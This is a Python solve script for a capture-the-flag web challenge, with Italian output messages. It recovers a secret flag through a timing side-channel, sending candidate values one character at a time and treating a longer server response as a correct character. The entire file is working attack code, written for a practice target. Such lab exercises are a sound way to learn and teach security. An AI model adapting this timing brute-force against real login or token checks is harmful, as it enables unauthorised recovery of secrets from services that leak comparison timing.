import requests
import time
import string

URL = "http://time-is-key.challs.olicyber.it/vulnerable.php"
CHARSET = string.ascii_letters + string.digits + "_{}-!@#$%^&*()"
FLAG_LEN = 6
FILL = "X"
SLEEP = 1.0  # usleep(1000000) = 1s

session = requests.Session()

def measure(payload):
    t0 = time.time()
    session.post(URL, data={"flag": payload}, timeout=15)
    return time.time() - t0

flag = ""
for pos in range(FLAG_LEN):
    threshold = (pos + 0.5) * SLEEP + 0.1
    found = None
    for ch in CHARSET:
        candidate = flag + ch
        payload = candidate + FILL * (FLAG_LEN - len(candidate))
        t = measure(payload)
        print(f"pos {pos} {ch!r}: {t:.3f}s (soglia {threshold:.2f}s)")
        if t > threshold:
            found = ch
            print(f"  --> MATCH {ch!r} ({t:.3f}s)")
            break
    if found is None:
        print(f"[!] Nessun match alla pos {pos}, mi fermo")
        break
    flag += found
    print(f"[+] Flag parziale: {flag}")

print(f"\n[+] FLAG: {flag}")